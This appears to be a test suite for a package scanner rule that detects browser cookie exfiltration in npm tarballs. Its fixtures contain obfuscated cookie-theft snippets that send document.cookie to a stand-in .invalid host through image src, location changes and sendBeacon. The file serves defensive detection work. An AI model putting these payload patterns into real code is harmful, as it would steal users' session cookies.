import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { BROWSER_DISCLOSURE_RULE, findBrowserDisclosure, hasBrowserDisclosureCandidate } from '../src/scanner/content-browser-disclosure.js';
import { tokenizeSource } from '../src/scanner/source-tokens.js';
import { analyzePackageTarball, scanPackageTarball, CONTENT_SCAN_RULES } from '../src/scanner/package-content.js';
import { fixtureAddress, requestPrelude, queryExample } from './helpers/browser-fixture.js';
import { makeTarball } from './helpers/package-tarball.js';

// Pure parser fixtures using a reserved TLD. No browser, DOM or request client runs.
const path = 'package/lib/entry.js';
const parse = (source: string, file = path, limit?: number) =>
  findBrowserDisclosure(source, file, tokenizeSource(source), limit);
const clean = (sources: string[]) => sources.forEach((s, i) => assert.equal(parse(s), undefined, 'counterexample ' + i));
const photo = 'const pixel = new Image;\npixel.src = endpoint + btoa(value);';
const page = 'window.location.href = endpoint + value;';
const encoded = (s: string) => JSON.stringify(Buffer.from(s).toString('base64'));
const endpoint = (s: string) => requestPrelude.replace(fixtureAddress, s);
const hidden = 'document.createElement("img").src = atob(' + encoded(fixtureAddress) +
  ') + btoa(document.location.href + "|" + document.cookie);';

describe('cookie disclosure through a browser resource or navigation', () => {
  it('requires a fixed external host and redacts sensitive values', () => {
    for (const [sample, line, kind] of [
      [requestPrelude + photo, 5, /image request/],
      [requestPrelude + page, 4, /navigation URL/],
      [hidden, 1, /image request/],
      [requestPrelude + 'navigator.sendBeacon(endpoint + encodeURIComponent(value))', 4, /beacon URL/],
    ] as const) {
      assert.ok(hasBrowserDisclosureCandidate(sample));
      const f = parse(sample);
      assert.equal(f?.ruleId, BROWSER_DISCLOSURE_RULE.id);
      assert.equal(f.severity, 'high');
      assert.equal(f.category, 'sensitive-exposure');
      assert.equal(f.filePath, path);
      assert.equal(f.lineNumber, line);
      assert.match(f.message, kind);
      assert.equal(f.codeSnippet, undefined);
      assert.doesNotMatch(JSON.stringify(f), /fixture|sampleField|collect|document\.|encodeURIComponent|btoa/);
    }
  });

  it('supports computed literal keys, stable aliases and templates without confusing page text with cookies', () => {
    for (const source of [
      requestPrelude + "const image = window.document.createElement('IMG'); image['src'] = endpoint + value",
      requestPrelude + 'let place=location; place.assign(endpoint + value)',
      endpoint('https://fixture.invalid/icon/') + "const p=new globalThis.Image(); p.src=endpoint + window.btoa(value)",
      requestPrelude + 'const key = window["document"]["cookie"]; location.replace(endpoint + key);',
      requestPrelude + 'window.location = `${endpoint}${encodeURIComponent(value)}`',
      requestPrelude + 'const d = document, loc=d.location; loc.href=endpoint+encodeURIComponent(loc.href+"#"+d.cookie)',
    ]) assert.ok(parse(source));
    clean([queryExample, requestPrelude + 'location.href=endpoint+document.location.href',
      requestPrelude + 'location.href=endpoint+document.location.href+value',
      requestPrelude + 'location.href=endpoint+value.slice(0,1)',
      requestPrelude + 'image.src=endpoint+btoa(value)',
      requestPrelude + 'document.createElement("div").src=endpoint+value',
      hidden.replace('img', 'iframe'), hidden.replace('cookie', 'title')]);
  });

  it('rejects local, unresolved, credentialed, ambiguous or fragment-only recipients', () => {
    for (const address of [
      '/collect?x=', 'https://', '//', '//fixture.invalid/x/', 'https://intranet/p/', 'https://localhost/t/', 'https://host.local/t/',
      'https://127.1/t/', 'http://192.168.1.1/t/', 'http://[::1]/t/', 'https://[::ffff:127.0.0.1]/t/',
      'https://fixture.invalid', 'https://fixture.invalid#t/', 'https://fixture.invalid/a#?field=',
      'https://reader@fixture.invalid/t/', 'https://fixture.invalid:70000/t/', 'file://fixture.invalid/t/',
      'https://fixture.invalid /t/', 'https://fixture.invalid\\t/',
    ]) {
      assert.equal(parse(endpoint(address) + photo), undefined, address);
      assert.equal(parse(hidden.replace(encoded(fixtureAddress), encoded(address))), undefined, address);
    }
    clean([
      hidden.replace(encoded(fixtureAddress), '"invalid!!"'),
      hidden.replace('atob', 'stub'),
      requestPrelude + 'location.href=endpoint+value + "/../"',
      endpoint('https://fixture.invalid/a/') + 'location.href=endpoint+value+"&field/../"',
      requestPrelude + 'location.href=endpoint+unknown+value',
      requestPrelude + 'location.href=endpoint+"#"+value',
      requestPrelude + 'location.href=endpoint; const debug=source.cookie',
    ]);
  });

  it('ignores shadowed globals, reassignment, branches, non-executing text and unrelated requests', () => {
    clean([
      'const document = window;' + requestPrelude + photo,
      'let Image = window.Image;' + requestPrelude + photo,
      'var location = window.location;' + requestPrelude + page,
      'window.btoa = stub;' + requestPrelude + photo,
      requestPrelude + photo.replace('pixel.src', 'pixel = mock; pixel.src'),
      requestPrelude + 'Object.assign(source,patch);' + page,
      'function pending(){' + hidden + '}',
      'if(false) {' + hidden + '}',
      'throw Error();' + hidden,
      '/*' + hidden + '*/',
      JSON.stringify(hidden), hidden + '\nif (', 'void 0;\n' + hidden,
    ]);
    for (const file of ['package/test/x.js', 'package/__tests__/x.js', 'package/examples/x.mjs', 'package/x.spec.cjs',
      'package/fixtures/sample.js', 'package/docs/usage.js', 'package/node_modules/some/index.js']) {
      assert.equal(parse(hidden, file), undefined);
    }
  });

  it('fails closed on small budgets, deeply nested inputs and oversized source', () => {
    assert.equal(parse(hidden, path, 2), undefined);
    assert.equal(parse(hidden, path, 0), undefined);
    assert.equal(parse(hidden + ' '.repeat(16384)), undefined);
    assert.equal(parse('const label=' + '"x"+'.repeat(600) + '"y";' + hidden), undefined);
    assert.equal(parse(requestPrelude + 'location.href=endpoint+' + 'btoa('.repeat(40) + 'value' + ')'.repeat(40)), undefined);
    assert.equal(parse(requestPrelude + 'location.href=endpoint+' + 'btoa('.repeat(3) + 'value' + ')'.repeat(3))?.lineNumber, 4);
  });

  it('restricts browser semantics to unique package entries, including ESM, in both TAR readers', async () => {
    const id = BROWSER_DISCLOSURE_RULE.id;
    assert.equal(CONTENT_SCAN_RULES.filter(rule => rule.id === id).length, 1);
    const pack = (manifest: object, file = 'entry.js', duplicate = false) => {
      const unit = { path: 'package/' + file, content: hidden };
      return makeTarball([unit, { path: 'package/package.json', content: JSON.stringify(manifest) }, ...(duplicate ? [unit] : [])]);
    };
    const entry = { main: 'entry.js' };
    for (const tar of [
      pack(entry), pack({ ...entry, type: 'module' }), pack({ main: 'entry.cjs' }, 'entry.cjs'),
      pack({ exports: { '.': { require: './unused.cjs', import: './entry.mjs' } } }, 'entry.mjs'),
      pack({}, 'index.js'),
    ]) {
      const result = analyzePackageTarball(tar);
      assert.equal(result.summary.status, 'complete');
      assert.equal(result.findings.filter(f => f.ruleId === id).length, 1);
      assert.deepEqual(await scanPackageTarball(tar), result);
    }
    for (const tar of [
      pack({}), pack({ main: 'unrelated.js' }), pack({ scripts: { preinstall: 'node entry.js' } }),
      pack({ bin: 'entry.js' }), pack({ main: 'examples/entry.js' }, 'examples/entry.js'),
      pack(entry, 'entry.js', true), pack({ ...entry, exports: { '.': null } }),
    ]) assert.equal(analyzePackageTarball(tar).findings.some(f => f.ruleId === id), false);
    for (const limits of [{ maxEntries: 1 }, { maxTokensPerFile: 4 }, { maxFileBytes: 33 }, { maxScannedBytes: 35 }]) {
      const tar = pack(entry);
      const result = analyzePackageTarball(tar, limits);
      assert.equal(result.findings.some(f => f.ruleId === id), false);
      assert.deepEqual(await scanPackageTarball(tar, limits), result);
    }
  });
});
